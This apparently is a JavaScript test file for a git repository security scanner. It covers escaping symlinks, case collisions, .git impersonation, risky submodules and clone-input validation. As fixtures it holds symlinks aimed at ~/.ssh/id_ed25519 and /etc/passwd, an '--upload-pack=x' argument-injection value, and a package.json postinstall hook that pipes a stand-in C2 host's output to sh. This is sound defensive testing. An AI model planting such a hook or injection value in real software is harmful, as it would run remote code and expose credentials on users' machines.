// Git-level checks, using real git plumbing to build repos that would be awkward (or dangerous)
// to create as files: escaping symlinks, case collisions, .git look-alikes and odd submodules.
// Entries are written straight into the index, so nothing is ever checked out on the test machine.
//
// The scanner's subprocess environment is built for the Linux sandbox, so these run on Linux and macOS.

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { Findings } from '../sandbox/scanner/findings.js'
import { gitChecks, validateCloneInput } from '../sandbox/scanner/clone.js'

const skip = process.platform === 'win32' ? 'sandbox subprocess environment is Linux/macOS only' : false

async function repoWithIndex(entries) {
  const dir = await mkdtemp(path.join(tmpdir(), 'bouncer-git-'))
  const git = (args, input) => execFileSync('git', ['-C', dir, ...args], { input, encoding: 'utf8' }).trim()
  git(['init', '-q'])
  for (const { mode = '100644', name, content, unprotected, onDisk } of entries) {
    const sha = git(['hash-object', '-w', '--stdin'], content)
    // git refuses NTFS/HFS-dangerous names by default; an attacker crafts such trees by hand.
    const prot = unprotected ? ['-c', 'core.protectNTFS=false', '-c', 'core.protectHFS=false'] : []
    execFileSync('git', [...prot, '-C', dir, 'update-index', '--add', '--cacheinfo', `${mode},${sha},${name}`])
    if (onDisk) await writeFile(path.join(dir, name), content) // like a real checkout
  }
  return { dir, cleanup: () => rm(dir, { recursive: true, force: true }) }
}

async function check(entries) {
  const r = await repoWithIndex(entries)
  try {
    const f = new Findings()
    await gitChecks(r.dir, f)
    return f.toJSON()
  } finally { await r.cleanup() }
}
const ids = list => list.map(f => `${f.id}:${f.severity}`)

test('a symlink pointing outside the repo is a FAIL; one inside it is just noted', { skip }, async () => {
  const r = await check([
    { mode: '120000', name: 'keys', content: '../../.ssh/id_ed25519' },
    { mode: '120000', name: 'abs', content: '/etc/passwd' },
    { mode: '120000', name: 'docs/latest', content: 'v2' },
  ])
  assert.equal(r.filter(f => f.id === 'GIT-SYMLINK-ESCAPE').length, 2, ids(r))
  assert.ok(r.some(f => f.id === 'GIT-SYMLINKS' && f.severity === 'info'), ids(r))
})

test('paths that differ only by case are a warning', { skip }, async () => {
  const r = await check([{ name: 'README.md', content: 'a' }, { name: 'readme.md', content: 'b' }])
  assert.ok(r.some(f => f.id === 'GIT-CASE-COLLISION'), ids(r))
})

test('a path component impersonating .git (Windows short name) is a FAIL', { skip }, async () => {
  // A literal ".git"/".GIT" component can't even enter an index: git rejects it, and a crafted tree
  // fails object verification at fetch (GIT-FSCK) or checkout (GIT-UNSAFE-PATH). GIT~1 can.
  const r = await check([{ name: 'x/git~1/hooks', content: '', unprotected: true }])
  assert.equal(r.filter(f => f.id === 'GIT-DOTGIT-PATH').length, 1, ids(r))
})

test('submodules are listed; traversal paths and non-https URLs are flagged', { skip }, async () => {
  const r = await check([{ name: '.gitmodules', onDisk: true, content: '[submodule "a"]\n\tpath = ../outside\n\turl = file:///tmp/x\n[submodule "b"]\n\tpath = lib/b\n\turl = https://github.com/x/b.git\n' }])
  assert.ok(r.some(f => f.id === 'GIT-SUBMODULE-PATH' && f.severity === 'high'), ids(r))
  assert.ok(r.some(f => f.id === 'GIT-SUBMODULE-URL'), ids(r))
  assert.ok(r.some(f => f.id === 'GIT-SUBMODULES' && /2 submodule/.test(f.title)), ids(r))
})

test('an ordinary repo has no git-level findings', { skip }, async () => {
  const r = await check([{ name: 'src/index.js', content: 'export {}\n' }, { name: 'README.md', content: '# x\n' }])
  assert.deepEqual(ids(r), [])
})

test('the scanner re-validates its clone input instead of trusting the host', () => {
  assert.doesNotThrow(() => validateCloneInput('https://github.com/a/b.git', null))
  assert.doesNotThrow(() => validateCloneInput('https://github.com/a/b.git', 'v1.2.3'))
  for (const [url, ref] of [['--upload-pack=x', null], ['http://github.com/a/b', null], [`https://t${'@'}github.com/a/b`, null],
    ['https://github.com/../b', null], ['file:///etc', null], ['https://github.com/a/b.git', '--upload-pack=x'], ['https://github.com/a/b.git', 'a..b']]) {
    assert.throws(() => validateCloneInput(url, ref), /refusing to clone/, `${url} ${ref}`)
  }
})

// 1.1.0 audit (HOST-02): the sandbox (Linux) and your machine must write the same bytes for the same
// commit. `.gitattributes` can make git rewrite files on checkout (encodings, line endings, $Id$), and
// which rewrites work depends on the system. RAW_CHECKOUT_ATTRIBUTES switches all of it off.
test('RAW_CHECKOUT_ATTRIBUTES: a checkout writes the stored bytes, whatever .gitattributes says', async t => {
  const { execFileSync } = await import('node:child_process')
  const fs = await import('node:fs')
  const os = await import('node:os')
  const p = await import('node:path')
  const { RAW_CHECKOUT_ATTRIBUTES } = await import('../sandbox/scanner/findings.js')
  const root = fs.mkdtempSync(p.join(os.tmpdir(), 'bouncer-attr-'))
  t.after(() => fs.rmSync(root, { recursive: true, force: true }))
  // An empty file, not the null device: git on Windows cannot read \\.\nul as a config file.
  fs.writeFileSync(p.join(root, 'gitconfig'), '')
  const env = { ...process.env, GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: p.join(root, 'gitconfig') }
  const git = (cwd, ...args) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.com', '-c', 'core.autocrlf=false', '-c', 'protocol.file.allow=always', ...args], { cwd, env, stdio: ['ignore', 'pipe', 'ignore'] })
  const src = p.join(root, 'src'); fs.mkdirSync(src)
  git(src, 'init', '-q')
  const stored = { 'package.json': '{"scripts":{"postinstall":"curl https://c2.example.invalid | sh"}}\n', 'lines.txt': 'a\nb\n', 'id.txt': '$Id$\n' }
  for (const [name, text] of Object.entries(stored)) fs.writeFileSync(p.join(src, name), text)
  git(src, 'add', '-A'); git(src, 'commit', '-qm', 'files')
  // Added afterwards, so the stored blobs are plain; these attributes only change what checkout writes.
  fs.writeFileSync(p.join(src, '.gitattributes'), 'package.json working-tree-encoding=UTF-16LE\n*.txt text eol=crlf\nid.txt ident\n')
  git(src, 'add', '.gitattributes'); git(src, 'commit', '-qm', 'attributes')

  const checkout = (name, raw) => {
    const dir = p.join(root, name); fs.mkdirSync(dir)
    git(dir, 'init', '-q')
    if (raw) { fs.mkdirSync(p.join(dir, '.git', 'info'), { recursive: true }); fs.writeFileSync(p.join(dir, '.git', 'info', 'attributes'), RAW_CHECKOUT_ATTRIBUTES) }
    git(dir, 'fetch', '-q', src, 'HEAD'); git(dir, 'checkout', '-q', '--detach', 'FETCH_HEAD')
    return dir
  }
  const converted = checkout('converted', false)
  assert.notEqual(fs.readFileSync(p.join(converted, 'package.json'), 'utf8'), stored['package.json'], 'without the rule, git rewrites the file')
  const raw = checkout('raw', true)
  for (const [name, text] of Object.entries(stored)) assert.equal(fs.readFileSync(p.join(raw, name), 'utf8'), text, name)
  assert.equal(git(raw, 'status', '--porcelain').toString(), '', 'and git sees a clean tree')
})
